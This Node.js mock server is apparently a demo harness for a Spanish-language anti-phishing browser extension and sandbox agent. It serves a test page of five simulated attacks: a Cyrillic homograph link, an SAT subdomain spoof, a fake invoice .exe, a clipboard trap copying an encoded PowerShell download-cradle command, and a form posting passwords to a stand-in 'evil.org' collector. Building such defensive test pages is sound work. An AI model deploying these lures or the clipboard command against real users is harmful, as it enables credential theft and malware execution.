#!/usr/bin/env node
/**
 * Apolo — Local Mock AWS Core & Live Phishing/Sandbox Demo Harness
 * Allows Berny to test both the Chrome Extension (POST /v1/telemetry/browser)
 * and the Windows Sandbox Agent (POST /v1/sandbox/windows) independently of Xotla's EC2.
 */
const http = require('http');

const PORT = Number(process.env.APOLO_MOCK_PORT || process.env.AEGIS_MOCK_PORT || 8080);
const events = [];

function parseBody(req) {
  return new Promise((resolve) => {
    let raw = '';
    req.on('data', (c) => { raw += c; });
    req.on('end', () => {
      try { resolve(JSON.parse(raw)); } catch { resolve({ raw }); }
    });
  });
}

const server = http.createServer(async (req, res) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, X-API-Key');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');

  if (req.method === 'OPTIONS') {
    res.writeHead(204);
    return res.end();
  }

  if (req.method === 'POST' && (req.url === '/v1/telemetry/browser' || req.url === '/telemetry/browser')) {
    const body = await parseBody(req);
    events.push({ route: '/telemetry/browser', received_at: new Date().toISOString(), payload: body });
    console.log('\n[AWS MOCK] EVENTO EXTENSIÓN WEB RECIBIDO (POST /telemetry/browser):');
    console.log(JSON.stringify(body, null, 2));
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ status: 'ok', event_ingested: true, current_risk_score: 0.65 }));
  }

  if (req.method === 'POST' && (req.url === '/v1/sandbox/windows' || req.url === '/sandbox/windows')) {
    const body = await parseBody(req);
    events.push({ route: '/sandbox/windows', received_at: new Date().toISOString(), payload: body });
    console.log('\n[AWS MOCK] REPORTE WINDOWS SANDBOX RECIBIDO (POST /sandbox/windows):');
    console.log(JSON.stringify(body, null, 2));
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ status: 'ok', sandbox_ingested: true, current_risk_score: 0.88, risk_level: 'CRITICAL' }));
  }

  if (req.method === 'GET' && (req.url === '/v1/events' || req.url === '/events')) {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({ count: events.length, events }, null, 2));
  }

  // Laboratorio Interactivo de 5 Pruebas en Vivo para la Extensión Apolo
  // Política de TI (misma forma que debe publicar el backend: docs/ADMIN_POLICY_CONTRACT.md)
  if (req.method === 'GET' && (req.url === '/v1/policy' || req.url === '/policy')) {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    return res.end(JSON.stringify({
      version: 1,
      trusted_download_hosts: ['apolo.internal', 'aegisqro.internal'],
      protected_domains: ['apple-support.com', 'sat.gob.mx', 'bbva.mx', 'banorte.com', 'apolo.internal', 'aegisqro.internal'],
      dangerous_extensions: ['.exe', '.com', '.msi', '.bat', '.cmd', '.ps1', '.vbs', '.wsf', '.js', '.jse', '.hta', '.scr', '.pif', '.reg', '.iso', '.img', '.vhd', '.lnk', '.jar', '.apk', '.zip', '.rar', '.7z']
    }));
  }

  if (req.method === 'GET' && req.url === '/demo-phishing') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    return res.end(`<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Apolo — Laboratorio de Pruebas de Seguridad</title>
  <style>
    * { box-sizing: border-box; -webkit-font-smoothing: antialiased; }
    body { margin: 0; font-family: -apple-system, BlinkMacSystemFont, "SF Pro Text", "Inter", "Segoe UI", sans-serif; background: #F5F5F7; color: #1D1D1F; line-height: 1.45; }
    .topbar { background: #FFFFFF; border-bottom: 1px solid #E8E8ED; padding: 16px 32px; display: flex; justify-content: space-between; align-items: center; }
    .brand { font-weight: 700; font-size: 15px; letter-spacing: -0.01em; }
    .sub { font-size: 12px; color: #6E6E73; }
    .container { max-width: 820px; margin: 32px auto; padding: 0 20px 48px; }
    h1 { margin: 0 0 6px; font-size: 28px; letter-spacing: -0.025em; }
    .intro { margin: 0 0 24px; font-size: 14px; color: #6E6E73; }
    .grid { display: grid; grid-template-columns: 1fr; gap: 14px; }
    .card { background: #FFFFFF; border: 1px solid #E8E8ED; border-radius: 20px; padding: 20px 22px; }
    .kicker { font-size: 10.5px; font-weight: 700; letter-spacing: 0.05em; text-transform: uppercase; color: #FF3B30; margin-bottom: 4px; }
    .card h2 { margin: 0 0 6px; font-size: 17px; }
    .card p { margin: 0 0 14px; font-size: 13px; color: #6E6E73; }
    .btn { display: inline-block; appearance: none; border: none; border-radius: 999px; background: #0071E3; color: #FFFFFF; padding: 10px 20px; font-size: 13px; font-weight: 600; text-decoration: none; cursor: pointer; }
    .btn:hover { background: #0077ED; }
    .cmd-box { font-family: 'SF Mono', 'Consolas', monospace; font-size: 12px; background: #F5F5F7; border: 1px solid #E8E8ED; border-radius: 12px; padding: 10px 12px; margin-bottom: 12px; word-break: break-all; }
    .form-row { display: flex; gap: 10px; flex-wrap: wrap; align-items: center; }
    input[type="password"] { flex: 1; min-width: 240px; padding: 10px 14px; border-radius: 999px; border: 1px solid #D2D2D7; font-size: 13px; }
  </style>
</head>
<body>
  <header class="topbar">
    <span class="brand">APOLO · LABORATORIO DE PRUEBAS</span>
    <span class="sub">Observa el escudo de tu barra de Chrome cambiar de verde a rojo</span>
  </header>
  <main class="container">
    <h1>Pruebas Interactivas de Protección</h1>
    <p class="intro">Haz clic en cualquiera de los 5 ataques simulados. Verás el bloqueo, el aviso en pantalla y el cambio del escudo verde al rojo en la barra de Chrome.</p>

    <div class="grid">
      <section class="card">
        <div class="kicker">Prueba 1 · Motor Rust / WebAssembly</div>
        <h2>Enlace Falso Homógrafo (Letra Cirílica)</h2>
        <p>Simula un correo falso hacia <code>https://аpple-support.com/login</code> usando la letra cirílica <code>а</code> en lugar de la <code>a</code> latina.</p>
        <a class="btn" href="https://\u0430pple-support.com/login">Abrir enlace falso (аpple-support.com)</a>
      </section>

      <section class="card">
        <div class="kicker">Prueba 2 · Suplantación de Subdominio</div>
        <h2>Dominio Falso Imitando al SAT</h2>
        <p>Intenta engañar al usuario usando <code>sat.gob.mx</code> como subdominio dentro de un sitio malicioso externo.</p>
        <a class="btn" href="https://sat.gob.mx.verificacion-fiscal.com/buzon">Abrir portal falso del SAT</a>
      </section>

      <section class="card">
        <div class="kicker">Prueba 3 · Delegación a Windows Sandbox</div>
        <h2>Descarga Evaluada por Sandbox (.exe)</h2>
        <p>Descarga <code>factura_noviembre.exe</code> sin bloquear al usuario en el navegador: al llegar a Descargas, Apolo Windows Sandbox lo analiza, detecta el payload malicioso y lo aísla.</p>
        <a class="btn" href="/factura_noviembre.exe" download="factura_noviembre.exe">Descargar factura_noviembre.exe</a>
      </section>

      <section class="card">
        <div class="kicker">Prueba 4 · Anti-ClickFix / Portapapeles</div>
        <h2>Secuestro de Portapapeles con Comando PowerShell</h2>
        <p>Al pulsar el botón, la página intenta copiar un comando codificado malicioso a tu portapapeles; Apolo lo intercepta y neutraliza.</p>
        <div id="cmdText" class="cmd-box">powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA</div>
        <button id="copyTrapBtn" type="button" class="btn">Copiar comando trampa</button>
      </section>

      <section class="card">
        <div class="kicker">Prueba 5 · Anti-Robo de Contraseñas</div>
        <h2>Formulario que Envía Tu Contraseña a un Tercero</h2>
        <p>Haz clic dentro del campo de contraseña o intenta enviar el formulario hacia un dominio externo atacante.</p>
        <form class="form-row" action="https://recolector-externo.evil.org/steal" method="POST">
          <input type="password" placeholder="Haz clic aquí o escribe algo para probar la alarma" />
          <button type="submit" class="btn">Enviar contraseña</button>
        </form>
      </section>
    </div>
  </main>
  <script>
    document.getElementById('copyTrapBtn').addEventListener('click', function () {
      var el = document.getElementById('cmdText');
      var range = document.createRange();
      range.selectNodeContents(el);
      var sel = window.getSelection();
      sel.removeAllRanges();
      sel.addRange(range);
      document.execCommand('copy');
      sel.removeAllRanges();
    });
  </script>
</body>
</html>`);
  }

  if (req.method === 'GET' && req.url === '/factura_noviembre.exe') {
    res.writeHead(200, {
      'Content-Type': 'application/octet-stream',
      'Content-Disposition': 'attachment; filename="factura_noviembre.exe"'
    });
    return res.end('MZ-SIMULATED-MALICIOUS-PAYLOAD-POWERSHELL-ENC-185.220.101.4');
  }

  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ service: 'Apolo Mock AWS API', endpoints: ['/v1/telemetry/browser', '/v1/sandbox/windows', '/v1/events', '/demo-phishing'] }));
});

server.listen(PORT, () => {
  console.log(`Apolo Mock AWS Server & Demo Harness escuchando en http://127.0.0.1:${PORT}`);
});
